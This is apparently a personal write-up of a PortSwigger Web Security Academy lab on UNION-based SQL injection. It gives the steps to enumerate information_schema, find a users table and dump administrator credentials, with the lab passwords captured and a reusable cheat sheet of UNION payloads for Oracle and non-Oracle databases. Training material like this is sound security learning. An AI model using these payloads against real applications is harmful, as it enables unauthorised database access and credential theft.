# SQL Injection — Listing Database Contents (non-Oracle)

**Platform:** PortSwigger WSA | **Category:** Web / SQLi | **Difficulty:** Practitioner | **Date:** 2026-04-26 | **Status:** ✅

---

## Target
- **Host:** `0ae100c00419593c82b67a51007700b9.web-security-academy.net`
- **Уязвимость:** SQL Injection (UNION-based) — листинг БД через information_schema

---

## Суть

Магазин с уязвимым параметром `?category=`. Через UNION SELECT залезли в `information_schema.tables`, нашли таблицу `users_qklgdy`, из неё вытащили колонки и credentials администратора.

---

## Разведка

- Параметр `?category=Gifts'` → 500, инъекция есть
- `ORDER BY 2` → 200, `ORDER BY 3` → 500 — две колонки

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/filter?category=` | GET | Фильтрация товаров, уязвимый параметр |

---

## Эксплуатация

### Шаги
1. Получили список таблиц через `information_schema.tables` — нашли `users_qklgdy`
2. Получили колонки через `information_schema.columns` — `username_vhbtks`, `password_tsezrr`
3. Дампнули credentials, залогинились под `administrator`

### Итоговые пейлоады
```
# Список таблиц
' UNION SELECT table_name,NULL FROM information_schema.tables--+-

# Колонки таблицы
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_qklgdy'--+-

# Дамп credentials
' UNION SELECT username_vhbtks||'~'||password_tsezrr,NULL FROM users_qklgdy--+-
```

---

## Лут

| Что | Значение |
|-----|----------|
| administrator | `9np6yppeb8ty3h548tul` |
| wiener | `pjvqxvqyplxnojjy9jad` |
| carlos | `kglv4wq0n5uognkgqwiv` |

---

## Вывод

- `information_schema.tables` → список таблиц, `information_schema.columns` → колонки — стандартный маршрут для non-Oracle БД
- Имена таблиц и колонок могут быть рандомными (здесь `users_qklgdy`, `username_vhbtks`) — всегда смотреть весь список
- Oracle не имеет `information_schema`, там используется `all_tables` / `all_columns`

---

## Пейлоады на будущее

```sql
-- Список таблиц (non-Oracle)
' UNION SELECT table_name,NULL FROM information_schema.tables--

-- Список таблиц (Oracle)
' UNION SELECT table_name,NULL FROM all_tables--

-- Колонки таблицы (non-Oracle)
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--

-- Колонки таблицы (Oracle)
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--

-- Дамп (одна колонка)
' UNION SELECT username||'~'||password,NULL FROM users--

-- Дамп (две колонки)
' UNION SELECT username,password FROM users--
```

---

## References
- https://portswigger.net/web-security/sql-injection/examining-the-database
